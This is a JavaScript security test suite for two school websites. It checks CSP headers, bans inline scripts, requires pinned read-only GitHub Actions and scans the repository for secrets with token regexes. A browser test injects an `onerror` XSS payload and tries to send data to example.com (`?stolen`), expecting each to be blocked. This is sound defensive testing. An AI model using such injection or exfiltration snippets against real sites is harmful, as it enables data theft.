// The locks that are easy to take off by accident: the browser rules that Vercel sends
// with both websites, no code inside the pages, the GitHub actions pinned to a commit, and
// nothing secret in the repository. What the database refuses is tested in sql/14, sql/23
// and tests/oracle/attack_tests.sql.
import { describe, it, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { readFileSync, readdirSync } from 'node:fs';
import { createRequire } from 'node:module';
import { fileURLToPath } from 'node:url';
import { serve, headersOf, WEBSITE } from './support/serve.mjs';
import { API } from '../web/js/api.js';

const at = (path) => new URL('../' + path, import.meta.url);
const read = (path) => readFileSync(at(path), 'utf8');
const files = (dir, end) => readdirSync(at(dir), { recursive: true }).map((f) => `${dir}/${String(f).replaceAll('\\', '/')}`).filter((f) => f.endsWith(end));
const headers = (site) => Object.fromEntries(JSON.parse(read(`${site}/vercel.json`)).headers.find((h) => h.source === '/(.*)').headers.map((h) => [h.key, h.value]));
const rules = (site) => Object.fromEntries(headers(site)['Content-Security-Policy'].split('; ').map((r) => { const [name, ...values] = r.split(' '); return [name, values]; }));

describe('what the browser is told', () => {
  for (const site of ['web', 'website']) {
    it(`${site}: only its own files run, and no other page can hold it`, () => {
      const r = rules(site);
      assert.deepEqual(r['default-src'], ["'none'"], 'what is not listed is refused');
      assert.deepEqual(r['script-src'], ["'self'"]);
      assert.deepEqual(r['script-src-attr'], ["'none'"]);
      assert.deepEqual(r['object-src'], ["'none'"]);
      assert.deepEqual(r['frame-ancestors'], ["'none'"]);
      const h = headers(site);
      assert.equal(h['X-Content-Type-Options'], 'nosniff');
      assert.equal(h['X-Frame-Options'], 'DENY');
      assert.match(h['Strict-Transport-Security'], /max-age=\d{8}/);
      assert.equal(h['Cross-Origin-Opener-Policy'], 'same-origin');
      assert.match(h['Permissions-Policy'], /camera=\(\).*geolocation=\(\).*microphone=\(\).*payment=\(\)/);
    });

    it(`${site}: no script and no handler is written into a page`, () => {
      for (const path of files(site, '.html')) {
        const html = read(path);
        for (const [, attributes, code] of html.matchAll(/<script([^>]*)>([\s\S]*?)<\/script[^>]*>/gi)) assert.ok(/\bsrc=/i.test(attributes) && !code.trim(), `${path}: a script of its own file`);
        assert.doesNotMatch(html, /\son[a-z]+\s*=\s*["']/i, path);
        for (const [, src] of html.matchAll(/<(?:script|link)[^>]*?\b(?:src|href)="(https?:[^"]+)"/gi)) assert.match(src, /^https:\/\/oracleapex\.com$|^https:\/\/stso/, `${path} loads ${src}`);
      }
      for (const path of files(`${site}/js`, '.js')) {
        const js = read(path);
        assert.doesNotMatch(js, /\beval\(|new Function\(|document\.write\(|\son(click|load|error|input|submit)=["']/, path);
      }
    });
  }

  it('only the pictures of the emails may be shown by another website, because a mail program is one', async () => {
    const [web, website] = await Promise.all([headersOf(fileURLToPath(at('web/'))), headersOf(WEBSITE)]);
    const may = (h) => h['cross-origin-resource-policy'];
    for (const path of ['/', '/index.html', '/js/api.js', '/sw.js', '/assets/stso-mark.png', '/assets/mail', '/assets/mailbox/x.png']) assert.equal(may(web(path)), 'same-origin', path);
    for (const file of readdirSync(at('web/assets/mail'))) {
      const h = web(`/assets/mail/${file}`);
      assert.equal(may(h), 'cross-origin', file);
      assert.equal(h['x-content-type-options'], 'nosniff', 'and the other rules stay');
      assert.match(file, /\.png$/, 'nothing but pictures in there');
    }
    assert.equal(may(website('/')), 'same-origin');
  });

  it('the student website may talk to its own database address, and to nothing else', () => {
    const [own, database, ...more] = rules('web')['connect-src'];
    assert.equal(own, "'self'");
    assert.deepEqual(more, []);
    assert.ok(API.startsWith(database) && database.endsWith('/'), `${API} is inside ${database}`);
    assert.equal(rules('website')['connect-src'], undefined, 'the official website asks nobody');
  });

  it('the teachers\' app puts no HTML together from text', () => {
    for (const path of files('apex', '.js')) assert.doesNotMatch(read(path), /\.(inner|outer)HTML\s*[+]?=|insertAdjacentHTML|document\.write\(|\beval\(|new Function\(/, path);
  });
});

describe('the repository', () => {
  it('the GitHub actions are pinned to a commit and can only read', () => {
    for (const path of files('.github/workflows', '.yml')) {
      const text = read(path);
      const used = [...text.matchAll(/uses: (\S+)/g)].map((m) => m[1]);
      assert.ok(used.length > 0, path);
      for (const action of used) assert.match(action, /@[0-9a-f]{40}$/, `${path}: ${action}`);
      assert.match(text, /^permissions:\r?\n {2}contents: read\r?$/m, path);
      assert.doesNotMatch(text, /pull_request_target|\$\{\{\s*github\.event\.(issue|comment|pull_request\.(title|body|head\.ref))/, path);
    }
  });

  it('holds no password, key or token', (t) => {
    let list;
    try { list = execFileSync('git', ['ls-files', '-z'], { cwd: at('.'), encoding: 'utf8' }).split('\0').filter(Boolean); } catch { t.skip('not a git checkout'); return; }
    const secret = /-----BEGIN [A-Z ]*PRIVATE KEY|\bgh[pousr]_[A-Za-z0-9]{30,}|\bgithub_pat_[A-Za-z0-9_]{30,}|\bAKIA[0-9A-Z]{16}\b|\bsk-[A-Za-z0-9_-]{30,}|\b[MNO][A-Za-z\d_-]{23,27}\.[A-Za-z\d_-]{6}\.[A-Za-z\d_-]{27,}|discord(?:app)?\.com\/api\/webhooks\/\d+/;
    const found = [];
    for (const path of list) {
      assert.doesNotMatch(path, /(^|\/)\.env|\.(pem|key|p12|pfx|wallet)$|credentials/i, `${path} does not belong in the repository`);
      if (/\.(png|jpg|jpeg|webp|woff2|ico|pdf|zip)$/i.test(path)) continue;
      let text = '';
      try { text = read(path); } catch { continue; } // deleted, or a folder
      if (secret.test(text)) found.push(path); // the file only, never the secret
    }
    assert.deepEqual(found, []);
  });
});

describe('in a browser', () => {
  let chromium = null;
  try { ({ chromium } = createRequire(import.meta.url)('playwright')); } catch { /* skipped below */ }
  let servers = [];
  let browser = null;
  let why = chromium ? null : 'Playwright is not installed';
  before(async () => {
    servers = await Promise.all([serve(), serve(0, '127.0.0.1', WEBSITE)]);
    if (!chromium) return;
    try { browser = await chromium.launch(); } catch (err) { why = `Chromium did not start: ${err.message.split('\n')[0]}`; }
  });
  after(async () => { if (browser) await browser.close(); servers.forEach((s) => s.close()); });

  it('signing in reaches the database, and code that slipped in reaches nobody', async (t) => {
    if (!browser) { if (process.env.CI) throw new Error(why); t.skip(why); return; }
    const ctx = await browser.newContext();
    t.after(() => ctx.close());
    const asked = [];
    await ctx.route(/^https?:\/\/(?!127\.0\.0\.1)/, (route) => {
      asked.push(route.request().url());
      return route.fulfill({ status: 401, contentType: 'application/json', headers: { 'access-control-allow-origin': '*' }, body: '{"ok":false,"message":"Email or password is wrong."}' });
    });
    const page = await ctx.newPage();
    await page.goto(`http://127.0.0.1:${servers[0].address().port}/`);
    await page.fill('#l-email', 'm-1004');
    await page.fill('#l-pw', 'not-the-password');
    await page.click('#l-submit');
    await page.waitForSelector('#l-status:has-text("Email or password is wrong.")');
    assert.deepEqual(asked, [`${API}auth/login`]);
    const tried = await page.evaluate(async () => {
      const out = {};
      const go = (url) => fetch(url, { method: 'POST', body: 'x' }).then(() => 'sent', () => 'refused');
      out.other = await go('https://example.com/');
      out.sameHost = await go('https://oracleapex.com/ords/somebody-else/api/x');
      const s = document.createElement('script'); s.textContent = 'window.ran = 1'; document.body.append(s);
      const d = document.createElement('div'); d.innerHTML = '<img src="x" onerror="window.ran = 2">'; document.body.append(d);
      out.picture = await new Promise((done) => { const i = new Image(); i.onload = () => done('sent'); i.onerror = () => done('refused'); i.src = 'https://example.com/?stolen'; });
      await new Promise((done) => { setTimeout(done, 300); });
      return { ...out, ran: window.ran ?? null };
    });
    assert.deepEqual(tried, { other: 'refused', sameHost: 'refused', picture: 'refused', ran: null });
    assert.equal(asked.length, 1);
  });

  it('every page of the official website works with these rules', async (t) => {
    if (!browser) { if (process.env.CI) throw new Error(why); t.skip(why); return; }
    const ctx = await browser.newContext({ reducedMotion: 'reduce' });
    t.after(() => ctx.close());
    const problems = [];
    await Promise.all(files('website', '.html').map(async (path) => {
      const page = await ctx.newPage();
      page.on('console', (m) => { if (m.type() === 'error' && !/404/.test(m.text())) problems.push(`${path}: ${m.text()}`); });
      page.on('pageerror', (e) => problems.push(`${path}: ${e.message}`));
      await page.goto(`http://127.0.0.1:${servers[1].address().port}/${path.slice('website/'.length)}`, { waitUntil: 'load' });
      await page.waitForTimeout(300);
    }));
    assert.deepEqual(problems, []);
  });
});
